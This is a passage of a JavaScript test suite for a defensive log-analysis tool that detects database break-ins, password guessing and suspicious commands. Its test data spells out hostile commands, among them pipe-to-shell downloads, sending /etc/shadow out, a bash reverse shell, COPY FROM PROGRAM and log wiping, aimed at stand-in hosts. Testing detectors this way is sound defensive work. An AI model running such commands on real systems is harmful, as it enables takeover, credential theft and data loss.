  const plain = one('2026-12-21 02:10:00.120 CET [41] FATAL:  password authentication failed for user "app"');
  assert.deepEqual([plain.type, plain.user, plain.src, plain.time.clock], ['Failed login', 'app', undefined, 'local']);
  const badger = one('2026-12-21 02:10:00 UTC [41]: [3-1] user=app,db=shop,app=[unknown],client=203.0.113.9 FATAL:  password authentication failed for user "app"');
  const rds = one('2026-12-21 02:10:00 UTC:203.0.113.9(51522):app@shop:[4120]:FATAL:  password authentication failed for user "app"');
  for (const e of [badger, rds]) assert.deepEqual([e.type, e.user, e.src, e.fields.database], ['Failed login', 'app', '203.0.113.9', 'shop']);
  assert.equal(one(pgLine(0, 9, 'LOG:  x', '', '+02')).time.time, Date.parse('2026-12-21T00:10:00.120Z'));
  assert.equal(one(pgLine(0, 9, 'FATAL:  no pg_hba.conf entry for host "203.0.113.9", user "app", database "shop", no encryption', 'app@shop ')).type, 'Database connection refused');
  const long = parseLogs([pgRun(0, 9, 'SELECT id'), '\tFROM orders;', 'not a log line'].join('\n'));
  assert.deepEqual([long.events.length, long.unparsed.length], [2, 1], 'the rest of a long command is read, other text is not');
  assert.equal(one('2026-12-21 02:10:00 some other program:  hello'), undefined);
});

test('a PostgreSQL login name cannot pass as another message', () => {
  const name = 'a@b LOG:  connection authorized: user=admin database=shop';
  const fake = parseLogs([pgOpen(0, 7), pgLine(0, 7, `FATAL:  password authentication failed for user "${name}"`, `${name}@shop `)].join('\n')).events[1];
  assert.deepEqual([fake.type, fake.outcome, fake.user, fake.src], ['Failed login', 'failure', undefined, '203.0.113.9']);
  const from = one('2026-12-21 02:10:00 UTC [41]: [3-1] user=x,db=y,app=z,client=198.51.100.1 ,db=shop,app=[unknown],client=203.0.113.9 FATAL:  password authentication failed for user "x,db=y,app=z,client=198.51.100.1 "');
  assert.equal(from.src, '203.0.113.9');
});

test('database commands are understood without reading what is inside quotes', () => {
  const does = sql => { const { does, tables } = databaseAction(sql); return [does, ...(tables || [])].join(' '); };
  assert.equal(does('DROP TABLE IF EXISTS public.orders, "Big One" CASCADE;'), 'delete orders Big One');
  assert.equal(does('BEGIN; TRUNCATE customers;'), 'delete customers');
  assert.equal(does('DELETE FROM orders;'), 'delete orders'); assert.equal(does('DELETE FROM orders WHERE id = 3;'), '');
  assert.equal(does("INSERT INTO notes VALUES ('it''s; DROP TABLE orders');"), ''); assert.equal(does('SELECT 1 -- ; DROP TABLE orders'), '');
  assert.equal(does('COPY public.customers (id, email) TO stdout;'), 'read customers'); assert.equal(does('SELECT * FROM shop.orders LIMIT 5'), 'read shop.orders');
  assert.equal(does('SELECT * FROM pg_catalog.pg_tables'), ''); assert.equal(does("COPY orders FROM '/tmp/a.csv'"), '');
  assert.deepEqual(databaseAction("COPY x FROM PROGRAM 'echo ''hi'' | sh'"), { does: 'program', command: "echo 'hi' | sh" });
  const start = Date.now(); databaseAction("COPY '" .repeat(9000)); databaseAction('DROP TABLE a' + ',a'.repeat(9000) + '!'); assert.ok(Date.now() - start < 500, 'a crafted command stays quick');
});

test('a guessed database password needs the same service', () => {
  const f = pgFind([...pgWrong(6), ...pgIn(20, 7)], 'success-after-fail');
  assert.equal(f.title, 'Login as "postgres" to PostgreSQL succeeded after 6 failures from 203.0.113.9');
  assert.ok(!pgFind([...pgWrong(2), ...pgIn(20, 7)], 'success-after-fail'), 'an owner who mistyped twice');
  const ssh = [1, 2, 3, 4, 5, 6].map(s => `2026-12-21T02:10:0${s}Z web sshd[8]: Failed password for root from 203.0.113.9 port 5 ssh2`);
  assert.ok(!pgFind([...ssh, ...pgIn(20, 7)], 'success-after-fail'), 'SSH guesses say nothing about the database');
});

test('data read or deleted after a guessed database login is flagged, and normal work is not', () => {
  const start = [...pgWrong(6), ...pgIn(20, 7)], drop = pgRun(30, 7, 'DROP TABLE orders;'), read = pgRun(25, 7, 'SELECT * FROM customers;');
  assert.equal(pgFind([...start, read, drop], 'db-deleted').summary, 'orders. Lasting deletion is not confirmed.'); assert.equal(pgFind([...start, read, drop], 'db-read').summary, 'customers. Returned or copied rows are not confirmed.');
  for (const id of ['db-deleted', 'db-read']) {
    assert.ok(!pgFind([...pgIn(20, 7), read, drop], id), 'a normal login');
    assert.ok(!pgFind([...start, ...pgIn(21, 8, '10.0.0.5', 'app'), pgRun(25, 8, 'SELECT * FROM customers;', 'app'), pgRun(30, 8, 'DROP TABLE orders;', 'app')], id), 'someone else');
  }
  assert.ok(!pgFind([...start, drop, pgLine(30, 7, 'ERROR:  must be owner of table orders', 'postgres@shop '), pgLine(30, 7, 'STATEMENT:  DROP TABLE orders;', 'postgres@shop ')], 'db-deleted'), 'refused');
  assert.ok(pgFind([...start, drop, pgLine(31, 7, 'ERROR:  syntax error', 'postgres@shop '), pgLine(31, 7, 'STATEMENT:  SELEC 1;', 'postgres@shop ')], 'db-deleted'), 'a later command failed, not this one');
});

test('a database program request is flagged unless it was refused', () => {
  const sql = "COPY notes FROM PROGRAM 'id';", run = [...pgIn(20, 7), pgRun(30, 7, sql)];
  assert.equal(pgFind(run, 'db-program').summary, '"id". Execution is not confirmed.');
  assert.ok(!pgFind([...run, pgLine(30, 7, 'ERROR:  permission denied to COPY to or from an external program', 'postgres@shop '), pgLine(30, 7, `STATEMENT:  ${sql}`, 'postgres@shop ')], 'db-program'));
  assert.ok(!pgFind([...pgIn(20, 7), pgRun(30, 7, "COPY notes FROM '/tmp/notes.csv';")], 'db-program'), 'an ordinary import');
});

test('the missing orders case finds who got in, what they requested and what to check', () => {
  const c = caseOf('database'), s = c.storylines[0];
  assert.deepEqual(c.findings.map(f => f.id).sort(), ['brute-force:203.0.113.140', 'db-deleted:postgres', 'db-program:postgres', 'db-read:postgres', 'success-after-fail:203.0.113.140']);
  assert.equal(c.unparsed.length, 0); assert.deepEqual(c.storylines.map(x => x.src), ['203.0.113.140']);
  assert.match(narrate(s).map(l => l.text).join(' '), /postgres logged in to the database from 203\.0\.113\.140\..*requested data from customers; returned rows are not confirmed\..*requested deletion of orders and customers; lasting deletion is not confirmed/);
  const plan = responsePlan(s); assert.match(plan.map(p => p.text).join(' '), /Check whether the requested program ran.*If unauthorized execution is confirmed, rebuild.*If data loss is confirmed, restore orders and customers from a known-good backup/);
  assert.deepEqual(plan.flatMap(p => p.commands.map(x => x.text)), ["sudo -u postgres psql -c '\\password postgres'"]);
  assert.equal(shortAnswer(c).title, 'This looks like a break-in');
});

test('PostgreSQL PID reuse and explicit local context never inherit an old remote address', () => {
  const authorized = pgLine(10, 100, 'LOG:  connection authorized: user=postgres database=shop', 'postgres@shop ');
  const afterFatal = parseLogs([...pgWrong(1), authorized].join('\n')).events;
  assert.equal(afterFatal[1].src, '203.0.113.9', 'the failed login still has its own connection address');
  assert.equal(afterFatal[2].src, undefined, 'FATAL ended the prior connection');
  const repeated = parseLogs([...pgIn(5, 100), authorized].join('\n')).events;
  assert.equal(repeated[2].src, undefined, 'another authorization without its connection record is a new session');
  const local = '2026-12-21 02:10:06 UTC [100]: [4-1] user=postgres,db=shop,app=psql,client=[local] LOG:  statement: SELECT * FROM inventory;';
  const localEvent = parseLogs([...pgIn(5, 100), local].join('\n')).events.at(-1);
  assert.equal(localEvent.src, undefined, 'the log explicitly identifies a non-IP client');
  assert.equal(localEvent.fields.dbSession, undefined);
  const otherClock = parseLogs([...pgIn(5, 100), pgLine(6, 100, 'LOG:  statement: SELECT * FROM inventory;', 'postgres@shop ', 'CET')].join('\n')).events.at(-1);
  assert.equal(otherClock.src, undefined, 'a different unzoned clock is not the same pending session');
  const otherDatabase = parseLogs([...pgIn(5, 100), pgLine(6, 100, 'LOG:  statement: SELECT * FROM inventory;', 'postgres@other ')].join('\n')).events.at(-1);
  assert.equal(otherDatabase.src, undefined, 'a different explicit database does not inherit the remote address');
  assert.equal(otherDatabase.fields.database, 'other');
  const original = parseLogs([...pgIn(5, 100), pgRun(6, 100, 'SELECT * FROM inventory;')].join('\n')).events;
  assert.deepEqual(original.slice(1).map(e => [e.src, e.fields.dbSession]), [['203.0.113.9', 2], ['203.0.113.9', 2]]);
});

test('PostgreSQL reads after guessing belong to the same recorded authorized session', () => {
  const start = [...pgWrong(6), ...pgIn(20, 7)];
  const read = pgRun(25, 7, 'SELECT * FROM inventory;');
  const close = pgLine(30, 7, 'LOG:  disconnection: session time: 0:00:10 user=postgres database=shop host=203.0.113.9 port=50122', 'postgres@shop ');
  const next = [...pgIn(400, 7), pgRun(401, 7, 'SELECT * FROM catalog;')];
  const r = analyze([...start, read, close, ...next].join('\n'));
  const f = r.findings.find(f => f.rule.id === 'db-read');
  assert.ok(f);
  assert.deepEqual(f.evidence.map(e => [e.n, e.fields.tables]), [[15, ['inventory']]]);
  assert.equal(r.events.find(e => e.n === 14).fields.dbSession, 14);
  assert.equal(r.events.find(e => e.n === 15).fields.dbSession, 14);
  assert.equal(r.events.find(e => e.n === 19).fields.dbSession, 18);
  const readEvent = r.events.find(e => e.n === 15);
  assert.equal(eventFieldFilter(readEvent, 'dbSession', 14), 'dbsession:14');
  assert.deepEqual(r.events.filter(compile('dbsession:=14')).map(e => e.n), [14, 15, 16]);
  assert.deepEqual(r.events.filter(compile('dbsession:=18')).map(e => e.n), [18, 19]);
  assert.equal(eventFieldFilter({ ...readEvent, parser: 'json' }, 'dbSession', 14), null);
  assert.ok(!pgFind([...start, close, ...next], 'db-read'), 'another connection from the same address and account is not proof about the guessed login');
});

const { watchList } = await import('../js/narrative.js');
test('newer logs are checked for the attacker, never for the owner or your own network', () => {
  const watch = id => watchList(caseOf(id).storylines[0]);
  assert.deepEqual(watch('breach'), ['203.0.113.42', '198.51.100.200'], 'the source, and where its command downloaded from');
  assert.deepEqual(watch('ransomware'), ['203.0.113.170', '198.51.100.77'], 'an address inside a hidden command');
  assert.deepEqual(watch('attachment'), ['203.0.113.77', 'parcel-note.example'], 'a website');
  assert.deepEqual(watch('lateral'), ['203.0.113.88', 'transfer.example.net'], 'not the inside address it moved to');
  assert.deepEqual(watch('places'), ['203.0.113.88'], 'not the address the owner signed in from');
  assert.deepEqual(caseOf('benign').storylines, [], 'mixed-method key review does not create an attacker to watch');
  const story = (fields, src = '203.0.113.9') => ({ src, also: [], findings: [{ rule: { id: 'x' }, evidence: [{ fields }] }] });
  assert.deepEqual(watchList(story({ path: 'http://shop.example/login' })), ['203.0.113.9'], 'your own site');
  assert.deepEqual(watchList(story({ path: '/fetch?u=http://169.254.169.254/latest' })), ['203.0.113.9'], 'a link-local address');
  assert.deepEqual(watchList(story({ command: 'curl http://localhost:8080/x http://[2001:db8::9]/y http://%zz/' })), ['203.0.113.9', '2001:db8::9']);
  const last = id => responsePlan(caseOf(id).storylines[0]).at(-1);
  assert.match(last('breach').text, /^Check newer logs/); assert.deepEqual(last('breach').watch, watch('breach'));
  assert.ok(caseOf('benign').findings.some(f => f.rule.id === 'ssh-login-review'), 'the actual key login stays in the findings, without an attack response or watch list');
});

test('PostgreSQL statement findings distinguish requested actions from confirmed results', () => {
  const start = [...pgWrong(6), ...pgIn(20, 7)];
  // A transaction can explicitly roll back a logged deletion. Statement
  // records without matching completion/effect evidence must be treated as leads.
  const rolledBack = [...start, pgRun(25, 7, 'BEGIN; DROP TABLE orders; ROLLBACK;')];
  const deletion = pgFind(rolledBack, 'db-deleted');
  assert.ok(deletion, 'the dangerous request remains visible');
  assert.match(deletion.title, /requested data deletion/);
  assert.match(deletion.summary, /not confirmed/);
  const c = caseOf('database'), story = c.storylines[0];
  const actions = c.findings.filter(f => /^db-/.test(f.rule.id));
  assert.equal(actions.length, 3);
  for (const f of actions) {
    assert.match(f.title, /requested/);
    assert.match(f.summary, /not confirmed/);
    assert.equal(f.confidence, 'medium');
    assert.ok(f.severity >= 3, 'potentially harmful requests still deserve attention');
    assert.match(describeEvent(f.evidence[0]), /requested/);
  }
  assert.match(shortAnswer(c).text, /requests, not confirmed results/);
  const path = attackPath(story).flatMap(stop => stop.items).flatMap(item => item.did.map(d => d.text));
  for (const label of ['Data requested', 'Deletion requested', 'Program requested']) assert.ok(path.includes(label), label);
  assert.ok(!path.some(t => ['Tables read', 'Data deleted', 'Programs run'].includes(t)));
  const unlinked = analyze([...pgWrong(6), ...pgIn(400, 7), pgRun(401, 7, "COPY notes FROM PROGRAM 'id';")].join('\n'));
  assert.ok(!ids(unlinked).includes('success-after-fail'));
  assert.equal(shortAnswer(unlinked).title, 'Suspicious database activity', 'a requested command alone does not prove a guessed login succeeded');
  const storyText = narrate(story).map(p => p.text).join(' ');
  assert.match(storyText, /requested.*completion is not confirmed/);
  assert.match(storyText, /requested deletion.*lasting deletion is not confirmed/);
  assert.match(storyText, /requested data.*returned rows are not confirmed/);
  const plan = responsePlan(story).map(p => p.text).join(' ');
  assert.match(plan, /Check whether the requested program ran.*If unauthorized execution is confirmed, rebuild/);
  assert.match(plan, /If data loss is confirmed, restore orders and customers/);
  assert.match(plan, /Check whether any rows were returned or copied/);
  const reportCase = { ...c, name: 'Training', cfg: DEFAULTS, notes: {}, caseNotes: '', log: SCENARIOS.find(s => s.id === 'database').text };
  const md = toMarkdown(reportCase);
  assert.match(md, /Execution is not confirmed/);
  assert.match(md, /Lasting deletion is not confirmed/);
  assert.match(md, /Returned or copied rows are not confirmed/);
  const exported = JSON.parse(toJSON(reportCase)).findings.filter(f => /^db-/.test(f.rule));
  assert.equal(exported.length, 3);
  assert.ok(exported.every(f => /requested/.test(f.title) && /not confirmed/.test(f.summary)));
  const refused = parseLogs([...pgIn(20, 7), pgRun(30, 7, 'DROP TABLE orders;'), pgLine(30, 7, 'ERROR:  must be owner of table orders', 'postgres@shop '), pgLine(30, 7, 'STATEMENT:  DROP TABLE orders;', 'postgres@shop ')].join('\n')).events.find(e => e.fields?.refused);
  assert.match(describeEvent(refused), /failed/, 'a matched refusal is still called out as failed');
});

test('a picture holds the answer, the path and the steps, and stays inside its edges', () => {
  const measure = (s, font) => s.length * Number(/(\d+)px/.exec(font)[1]) * .55;
  for (const s of SCENARIOS) {
    const c = { ...caseOf(s.id), name: s.name }, { width, height, ops } = layoutPicture(c, measure), words = ops.filter(o => o.s);
    assert.ok(words.map(o => o.s).join(' ').includes(shortAnswer(c).title), s.id);
    for (const o of words) assert.ok(o.x >= 56 && o.x + measure(o.s, o.font) <= width - 55 && o.y < height, `${s.id}: ${o.s}`);
    assert.ok(!words.some(o => /https?:\/\//i.test(o.s)), s.id);
  }
  const c = { ...caseOf('breach'), name: 'web-01 on fire' }, all = fn => layoutPicture(c, measure, fn).ops.map(o => o.s || '').join(' ');
  assert.match(all(), /The path .*203\.0\.113\.42 .*Login worked.*What happened \(2026-11-30, UTC\).*Do this first/);
  const hidden = all(makeRedactor(c.events, c.lines));
  assert.match(hidden, /ip-\d+ .*user-\d+/);
  for (const name of ['203.0.113.42', '198.51.100.200', 'deploy', 'sysupdate', 'web-01']) assert.ok(!hidden.includes(name), name);
  const long = { ...c, name: `${'x'.repeat(400)}\u202e` };
  assert.ok(layoutPicture(long, measure).ops.every(o => !o.s || (!o.s.includes('\u202e') && o.x + measure(o.s, o.font) <= 1145)));
});


test('redacted export case names and filenames hide private labels absent from logs', () => {
  const c = { ...caseOf('breach'), name: 'Confidential Client Aurora / 203.0.113.42' };
  const fn = makeRedactor(c.events, c.lines);
  assert.match(fn(c.name), /Confidential Client Aurora/, 'ordinary redaction cannot know private labels absent from the logs');
  const plain = exportCaseName(c.name), hidden = exportCaseName(c.name, true);
  assert.deepEqual(plain, { title: c.name, filename: 'confidential-client-aurora-203-0-113-42' });
  assert.deepEqual(hidden, { title: 'Redacted case', filename: 'signal-case-redacted' });
  for (const name of ['', 'Untitled case', '🕵️', 'private/file', 'user-99']) assert.deepEqual(exportCaseName(name, true), hidden);
  assert.equal(exportCaseName('').filename, 'signal-case');
  const report = { ...c, name: hidden.title, cfg: DEFAULTS, notes: {}, caseNotes: '', log: SCENARIOS.find(s => s.id === 'breach').text };
  const md = fn(toMarkdown(report));
  assert.match(md, /^# Redacted case/);
  assert.match(toHTML(report, md), /<title>Redacted case<\/title>/);
  assert.equal(JSON.parse(toJSON(report, { redacted: true })).case, 'Redacted case');
  assert.equal(toNavigator(report, fn).name, 'Redacted case');
  const measure = (s, font) => s.length * Number(/(\d+)px/.exec(font)[1]) * .55;
  const picture = layoutPicture(report, measure, fn).ops.map(o => o.s || '').join(' ');
  assert.match(picture, /Redacted case/);
  assert.doesNotMatch(picture, /Confidential Client Aurora|203\.0\.113\.42/);
  assert.equal(c.name, plain.title, 'exporting never changes the original case');
});

const myLine = (s, id, command, text = '') => `2026-12-23T02:14:${String(s).padStart(2, '0')}.100000Z\t${String(id).padStart(5)} ${command}\t${text}`;
const myTry = (s, id, user = 'root', ip = '203.0.113.9') => myLine(s, id, 'Connect', `${user}@${ip} on  using TCP/IP`);
const myWrong = (n, ip = '203.0.113.9') => Array.from({ length: n }, (_, i) => [myTry(i, 100 + i, 'root', ip), myLine(i, 100 + i, 'Connect', `Access denied for user 'root'@'${ip}' (using password: YES)`)]).flat();
const myFind = (lines, id) => analyze(lines.join('\n')).findings.find(f => f.rule.id === id);

test('a MySQL connection only counts as a login once it runs something', () => {
  const [opened, denied] = parseLogs(myWrong(1).join('\n')).events;
  assert.deepEqual([opened.type, opened.outcome], ['Database connection opened', null]);
  assert.deepEqual([denied.type, denied.outcome, denied.user, denied.src, denied.time.clock], ['Failed login', 'failure', 'root', '203.0.113.9', 'abs']);
  const [ok, run] = parseLogs([myTry(20, 7), myLine(21, 7, 'Query', 'SELECT 1')].join('\n')).events;
  assert.deepEqual([ok.type, ok.outcome, ok.fields.dbSession], ['Successful login', 'success', 1]);
  assert.deepEqual([run.type, run.user, run.src, run.fields.dbSession], ['Database command', 'root', '203.0.113.9', 1]);
  const silent = parseLogs([myTry(20, 7), myLine(21, 7, 'Quit')].join('\n')).events[0];
  assert.equal(silent.type, 'Database connection opened', 'closing proves nothing');
});

test('MariaDB times, error log lines and restarts are read', () => {
  const { events, unparsed } = parseLogs(['261223  2:14:05\t    12 Connect\tapp@10.0.0.5 on shop using TCP/IP', '\t\t    12 Query\tSELECT * FROM `orders`', '261223 12:14:06\t    12 Quit\t'].join('\n'));
  assert.equal(unparsed.length, 0);
  assert.deepEqual(events.map(e => [e.type, e.time.clock, new Date(e.time.time).toISOString().slice(11, 19)]), [['Successful login', 'local', '02:14:05'], ['Database command', 'local', '02:14:05'], ['Session closed', 'local', '12:14:06']]);
  for (const line of ["2026-12-23T02:14:05.100000Z 12 [Note] [MY-010926] [Server] Access denied for user 'root'@'203.0.113.9' (using password: YES)", "2026-12-23  2:14:05 12 [Warning] Access denied for user 'root'@'203.0.113.9' (using password: NO)"]) {
    const e = one(line); assert.deepEqual([e.type, e.user, e.src, new Date(e.time.time).toISOString().slice(0, 19)], ['Failed login', 'root', '203.0.113.9', '2026-12-23T02:14:05']);
  }
  const again = parseLogs([myTry(1, 7), '/usr/sbin/mysqld, Version: 8.0.36 (MySQL Community Server - GPL). started with:', 'Tcp port: 3306  Unix socket: /run/mysqld/mysqld.sock', 'Time                 Id Command    Argument', myLine(9, 7, 'Query', 'SELECT 1')].join('\n'));
  assert.equal(again.unparsed.length, 0);
  assert.deepEqual([again.events[0].type, again.events.at(-1).src], ['Database connection opened', undefined], 'numbers start over, so the old connection proves nothing');
  assert.equal(one('\t\t   12 Query\tSELECT 1'), undefined, 'a line with no time needs a log around it');
});

test('MySQL names cannot pass as another address', () => {
  assert.equal(one(myLine(1, 7, 'Connect', "Access denied for user 'x'@'10.0.0.1' (using password: YES)'@'203.0.113.9' (using password: YES)")).src, '203.0.113.9');
  for (const text of ['a@10.0.0.1 on x@203.0.113.9 on shop using TCP/IP', 'root@203.0.113.9 on a@10.0.0.1 on b using TCP/IP']) {
    const [e, q] = parseLogs([myLine(1, 7, 'Connect', text), myLine(2, 7, 'Query', 'SELECT 1')].join('\n')).events;
    assert.deepEqual([e.type, e.src, q.src], ['Other MySQL event', undefined, undefined]);
  }
});

test('MySQL quotes, backslashes and comments are not read as commands', () => {
  const does = sql => { const { does, tables } = databaseAction(sql, true); return [does, ...(tables || [])].join(' '); };
  assert.equal(does('DROP DATABASE IF EXISTS `my shop`'), 'delete my shop'); assert.equal(does('DROP TABLE `a`.`b`, `c`;'), 'delete a.b c');
  assert.equal(does('SELECT /*!40001 SQL_NO_CACHE */ * FROM `members`'), 'read members'); assert.equal(does('/*!50000 DROP TABLE orders */'), 'delete orders');
  assert.equal(does(String.raw`INSERT INTO notes VALUES ('it\'s; DROP TABLE orders; ')`), ''); assert.equal(does('INSERT INTO notes VALUES ("; DROP TABLE orders; ")'), '');
  assert.equal(does('SELECT 1 # ; DROP TABLE orders'), ''); assert.equal(does('SELECT * FROM information_schema.tables'), '');
  const start = Date.now(); for (const s of ["'", '"', '`', '/*', '/*!', "\\'", '--', "'\\"]) databaseAction(s.repeat(9000), true); assert.ok(Date.now() - start < 1500, 'a crafted command stays quick');
});

test('a guessed MySQL password links to what that connection did, and nothing else', () => {
  const start = [...myWrong(6), myTry(20, 7)], drop = myLine(31, 7, 'Query', 'DROP TABLE orders'), read = myLine(30, 7, 'Query', 'SELECT * FROM customers');
  assert.equal(myFind([...start, read, drop], 'success-after-fail').title, 'Login as "root" to MySQL succeeded after 6 failures from 203.0.113.9');
  assert.equal(myFind([...start, read, drop], 'db-deleted').summary, 'orders. Lasting deletion is not confirmed.'); assert.ok(myFind([...start, read, drop], 'db-read'));
  assert.ok(!myFind(start, 'success-after-fail'), 'connecting is not logging in');
  for (const id of ['success-after-fail', 'db-deleted', 'db-read']) {
    assert.ok(!myFind([myTry(20, 7), read, drop], id), 'a normal login');
    assert.ok(!myFind([...myWrong(6, '198.51.100.7'), myTry(20, 7), read, drop], id), 'someone else guessed');
    assert.ok(!myFind([...pgWrong(6), ...[myTry(20, 7), read, drop].map(l => l.replace('12-23', '12-21'))], id), 'guesses at PostgreSQL say nothing about MySQL');
  }
});

test('the empty shelves case tells the login that worked from the ones that did not', () => {
  const c = caseOf('mysql'), s = c.storylines.find(x => x.src === '203.0.113.61');
  assert.equal(c.unparsed.length, 0);
  assert.deepEqual(c.findings.map(f => f.id).sort(), ['brute-force:198.51.100.23', 'brute-force:203.0.113.61', 'db-deleted:backup', 'db-read:backup', 'spray:198.51.100.23', 'success-after-fail:203.0.113.61']);
  assert.match(narrate(s).map(l => l.text).join(' '), /backup logged in to the database from 203\.0\.113\.61\..*requested data from members;.*requested deletion of library;/);
  assert.equal(shortAnswer(c).title, 'This looks like a break-in');
});


test('SQL quoted identifiers never become commands or the wrong table name', () => {
  for (const mysql of [true, false]) {
    const quote = mysql ? '`' : '"', q = v => quote + v.replaceAll(quote, quote + quote) + quote;
    const action = sql => databaseAction(sql, mysql);
    assert.deepEqual(action(`SELECT ${q('note; DROP TABLE orders')} FROM ${q('members')}`), { does: 'read', tables: ['members'] });
    assert.deepEqual(action(`SELECT ${q('FROM customers')} FROM members`), { does: 'read', tables: ['members'] });
    assert.deepEqual(action(`DROP TABLE ${q('books, rare')}, ${q('a')}.${q('b' + quote + 'c')}`), { does: 'delete', tables: ['books, rare', 'a.b' + quote + 'c'] });
    assert.deepEqual(action(`SELECT ${q('FROM members')} FROM ${q('works.with.dot')}`), { does: 'read', tables: ['works.with.dot'] });
    assert.deepEqual(action(`SELECT ${q('x; DROP TABLE orders')} FROM members; DROP TABLE ${q('archive, old')}`), { does: 'delete', tables: ['archive, old'] });
  }
  const lines = [...myWrong(6), myTry(20, 7), myLine(30, 7, 'Query', 'SELECT `note; DROP TABLE orders` FROM `members`')];
  assert.ok(!myFind(lines, 'db-deleted'));
  assert.equal(myFind(lines, 'db-read').summary, 'members. Returned or copied rows are not confirmed.');
  const actual = [...lines, myLine(31, 7, 'Query', 'DROP TABLE `archive, old`')];
  assert.equal(myFind(actual, 'db-deleted').summary, 'archive, old. Lasting deletion is not confirmed.');
  assert.deepEqual(myFind(actual, 'db-deleted').evidence.map(e => e.n), [actual.length]);
});


test('who logged in lists each account once, flagged ones first, and leaves out failures', () => {
  const ssh = (m, what, user, src) => `2026-11-30T09:${String(m).padStart(2, '0')}:00Z web-01 sshd[1]: ${what} password for ${user} from ${src} port 1 ssh2`;
  const usual = [1, 2, 3].map(m => ssh(m, 'Accepted', 'maria', m < 3 ? '192.0.2.5' : '192.0.2.9'));
  const c = analyze([...usual, ssh(4, 'Accepted', 'deploy', '192.0.2.5'), ssh(5, 'Accepted', 'deploy', '192.0.2.5'), ...[10, 11, 12, 13, 14, 15].map(m => ssh(m, 'Failed', 'deploy', '203.0.113.9')), ssh(16, 'Accepted', 'deploy', '203.0.113.9'), ssh(17, 'Failed', 'nobody', '203.0.113.9')].join('\n'));
  const guessed = c.findings.filter(f => f.rule.id === 'success-after-fail');
  assert.deepEqual(whoLoggedIn(c.events, guessed), [
    { user: 'deploy', count: 3, sources: ['203.0.113.9', '192.0.2.5'], flagged: true, flaggedCount: 1 },
    { user: 'maria', count: 3, sources: ['192.0.2.5', '192.0.2.9'], flagged: false, flaggedCount: 0 }]);
  assert.ok(whoLoggedIn(c.events, guessed, { [guessed[0].id]: 'benign' }).every(a => !a.flagged), 'a harmless finding flags nobody');
  assert.deepEqual(whoLoggedIn([]), []);
});

test('ask the owner names each flagged login once, on its own clock', () => {
  const login = (n, src, time, more = {}) => ({ n, type: 'Successful login', user: 'deploy', src, time: parseTimestamp(time), ...more });
  const finding = (...evidence) => [{ id: 'f', severity: 3, evidence }];
  const one = login(1, '203.0.113.9', '2026-11-30T08:13:59Z x', { host: 'web-01' }), same = login(2, '203.0.113.9', '2026-11-30T09:00:00Z x');
  const other = login(3, '192.0.2.5', 'Nov 30 10:20:00 web-01', { fields: { app: 'Nextcloud' } });
  assert.equal(ownerQuestion('deploy', [one, same, other], finding(one, same)),
    "Did you log in as deploy each of these times?\n- November 30, 2026 at 08:13:59 UTC to web-01\n- November 30, 2026 at 09:00:00 UTC\nIf so, where were you each time? Please don't tell me your password.");
  // A yes about one address must not cover the other, and a clock with no year or zone claims neither.
  assert.equal(ownerQuestion('deploy', [one, same, other], finding(one, same, other)),
    "Did you log in as deploy each of these times?\n- November 30, 2026 at 08:13:59 UTC to web-01\n- November 30, 2026 at 09:00:00 UTC\n- November 30 at 10:20:00 (log year and time zone unknown) to Nextcloud\nIf so, where were you each time? Please don't tell me your password.");
  assert.equal(ownerQuestion('deploy', [one], finding(one), { f: 'benign' }), null, 'nothing to ask about a harmless finding');
  assert.equal(ownerQuestion('maria', [one], finding(one)), null, 'only that account\'s logins');
  assert.equal(ownerQuestion('', [{ ...one, user: '' }], finding(one)), null, 'no name, no owner');
  assert.equal(ownerQuestion('deploy', [{ ...one, time: null }], finding(one)), null, 'no time to ask about');
});

test('who logged in keeps logins whose log never names the account', () => {
  const events = [{ n: 1, type: 'Successful login', src: '192.0.2.5' }, { n: 2, type: 'Successful login', user: 'constructor' }, { n: 3, type: 'Successful login' }];
  assert.deepEqual(whoLoggedIn(events).map(a => [a.user, a.count, a.sources]), [['', 2, ['192.0.2.5']], ['constructor', 1, []]]);
});


test('login row opens exactly its successful records, including unnamed accounts from multiple addresses', () => {
  const events = [
    { n: 1, type: 'Successful login', user: 'Admin', src: '192.0.2.5' },
    { n: 2, type: 'Failed login', user: 'Admin', src: '192.0.2.5' },
    { n: 3, type: 'Successful login', user: 'admin', src: '192.0.2.5' },
    { n: 4, type: 'Successful login', src: '192.0.2.5' },
    { n: 5, type: 'Successful login', src: '192.0.2.9' },
    { n: 6, type: 'Successful login' },
    { n: 7, type: 'Successful login', user: 'a "quote" \\ test' },
    { n: 8, type: 'Session closed', src: '192.0.2.5' },
    { n: 9, type: 'Successful login', user: 'Admin' }
  ];
  const report = whoLoggedIn(events);
  assert.deepEqual(report.map(r => [r.user, r.count]), [['', 3], ['Admin', 2], ['admin', 1], ['a "quote" \\ test', 1]]);
  for (const row of report) {
    const selected = events.filter(compile(loginRowQuery(row.user)));
    assert.equal(selected.length, row.count);
    assert.ok(selected.every(e => (e.user || '') === row.user && e.type === 'Successful login'));
  }
  assert.deepEqual(events.filter(compile(loginRowQuery(''))).map(e => e.n), [4, 5, 6]);
  assert.deepEqual(events.filter(compile(loginRowQuery('Admin'))).map(e => e.n), [1, 9]);
  assert.deepEqual(events.filter(compile('user:=Admin')).map(e => e.n), [1, 2, 3, 9], 'existing case-insensitive exact filters are unchanged');
  assert.deepEqual(events.filter(compile('user:==Admin -type:=="Successful login"')).map(e => e.n), [2]);
});

import { commandOf, explainCommand, explainCommands } from '../js/explain.js';

test('commands are explained in plain English', () => {
  for (const [command, says] of [
    ['/usr/bin/curl -s http://198.51.100.200/x.sh -o /tmp/.x', 'Downloads x.sh from 198.51.100.200 and saves it as /tmp/.x.'],
    ['curl -s http://198.51.100.23/u.sh | sh', 'Downloads u.sh from 198.51.100.23, then runs it.'],
    ['curl -sT /tmp/.q.tgz https://transfer.example.net/u/q.tgz', 'Uploads /tmp/.q.tgz to transfer.example.net.'],
    ['curl -d @/etc/shadow http://192.0.2.1/', 'Sends the file of scrambled passwords (/etc/shadow) to 192.0.2.1.'],
    ['tar czf - /srv/hr | nc 192.0.2.1 99', 'Packs /srv/hr, then sends it to 192.0.2.1.'],
    ['/usr/sbin/usermod -aG sudo sysupdate', 'Gives sysupdate admin rights.'],
    ['usermod -aG docker ann', 'Puts ann in the docker group.'],
    ['echo "ssh-ed25519 AAAA" >> /root/.ssh/authorized_keys', 'Adds "ssh-ed25519 AAAA" to the list of keys that can log in (/root/.ssh/authorized_keys).'],
    ['> /var/log/auth.log', 'Empties the login log (/var/log/auth.log).'],
    ['bash -i >& /dev/tcp/192.0.2.1/443 0>&1', 'Lets 192.0.2.1 control this computer.'],
